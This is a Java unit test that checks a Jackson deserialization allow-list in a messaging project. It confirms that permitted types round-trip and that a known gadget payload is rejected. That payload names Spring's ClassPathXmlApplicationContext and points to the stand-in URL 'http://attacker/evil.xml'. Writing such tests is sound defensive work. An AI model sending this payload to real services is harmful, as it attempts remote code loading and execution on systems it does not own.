package com.xy.lucky.connect.utils;

import com.xy.lucky.core.enums.IMessageType;
import com.xy.lucky.core.model.IMessageWrap;
import org.junit.jupiter.api.Test;

import static org.assertj.core.api.Assertions.assertThat;

/**
 * 校验类型化 MAPPER 的多态反序列化白名单加固：
 * 允许的本项目/JDK 类型可正常往返，非白名单第三方类（gadget 面）被拒绝。
 */
class JacksonUtilSecurityTest {

    @Test
    void allowedType_roundTrips() {
        IMessageWrap<Object> origin = IMessageWrap.builder()
                .code(IMessageType.SINGLE_MESSAGE.getCode())
                .requestId("req-1")
                .data("hello")
                .build();

        String json = JacksonUtil.toJSONString(origin);
        Object back = JacksonUtil.parseObject(json, Object.class);

        assertThat(back).isInstanceOf(IMessageWrap.class);
        assertThat(((IMessageWrap<?>) back).getRequestId()).isEqualTo("req-1");
    }

    @Test
    void disallowedThirdPartyType_isRejected() {
        // 典型 gadget 包名（无需类真实存在，校验器按类名前缀在解析前拒绝）
        String malicious = "[\"org.springframework.context.support.ClassPathXmlApplicationContext\","
                + " \"http://attacker/evil.xml\"]";

        // parseObject 捕获 InvalidTypeIdException(JsonProcessingException) 返回 null，即被拒绝
        Object result = JacksonUtil.parseObject(malicious, Object.class);

        assertThat(result).isNull();
    }
}
